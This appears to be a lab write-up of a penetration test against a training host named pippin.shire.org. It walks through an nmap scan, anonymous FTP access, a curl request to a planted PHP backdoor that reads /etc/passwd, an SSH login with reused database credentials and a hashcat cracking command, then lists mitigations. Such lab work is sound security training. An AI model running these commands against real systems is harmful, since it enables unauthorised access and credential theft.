# Overview

In this lab, we focused on exploiting **pippin.shire.org (10.0.5.25)**. The objective was to perform **Active Reconnaissance**, achieve **Remote Code Execution**, escalate privileges, and uncover sensitive data.

---

# Active Reconnaissance

### Network Scanning

We performed an Nmap scan to identify open ports, services, and versions:

```
sudo nmap -sV -sC -p- 10.0.5.25
```

This revealed several open ports and services:

- **Port 21 (FTP)** - vsftpd 3.0.3 (Allows anonymous login)
- **Port 22 (SSH)** - OpenSSH 8.2p1 Ubuntu
- **Port 80 (HTTP)** - Apache httpd 2.4.41
- **Port 3306 (MySQL)** - MySQL 5.7.31
- **Port 8000 (HTTP)** - Alternative HTTP Server

### FTP Service Enumeration

```
ftp 10.0.5.25
```
Using anonymous login:
```
Name: anonymous
Password: anonymous@domain.com
```
Files found:
```
- LocalSettings.php (Downloaded for further investigation)
```

---

# Remote Code Execution

During enumeration, we discovered a **simple-backdoor.php** file on the web server. This allowed remote code execution.

### Retrieving /etc/passwd File

The command to read the `/etc/passwd` file:
```
curl "http://10.0.5.25/simple-backdoor.php?cmd=cat /etc/passwd"
```

Accounts of Interest:
```
peregrin.took
mysql
```

---

# Loot

### Exploiting LocalSettings.php
The **LocalSettings.php** file contained credentials for the MediaWiki database:

```
DBuser: peregrin.took
DBpassword: (Extracted from LocalSettings.php)
```

By utilizing FTP, the file was transferred and inspected with:
```
cat LocalSettings.php
```

---

# Gaining Access as an Authorized User

We leveraged the credentials found in **LocalSettings.php** to attempt a login via SSH.

```
ssh peregrin.took@10.0.5.25
```

Successfully accessed the system and retrieved the user flag with:
```
cat /home/peregrin.took/user-flag.txt
```

---

# Elevation

Exploring further, we found a **MediaWiki database** where user credentials were stored. Cracking the hash with **hashcat**:

```
hashcat -m 0 -a 0 -o cracked.txt hash.txt /usr/share/wordlists/rockyou.txt
```

![image](https://github.com/user-attachments/assets/549ba3a2-dcbf-448f-b27a-f42ac92b61f9)

---

# Reflection

The lab demonstrated poor system configuration, including:
- Allowing anonymous FTP login.
- Misconfigured PHP backdoor allowing remote code execution.
- Storing sensitive credentials in readable files (**LocalSettings.php**).

### Mitigation Recommendations:
1. **Disable Anonymous FTP Access:** Restrict file access to authenticated users.
2. **Remove Unnecessary Backdoors:** Conduct a thorough audit of the server files.
3. **Secure Sensitive Files:** Ensure configuration files are not accessible through public FTP.
4. **Implement Stronger Password Policies:** Enforce complex passwords and store hashes securely.
5. **Regularly Update Services:** Patch outdated software and systems to prevent vulnerabilities.

This lab emphasized the importance of proper system configuration and strong security policies to avoid exploits.

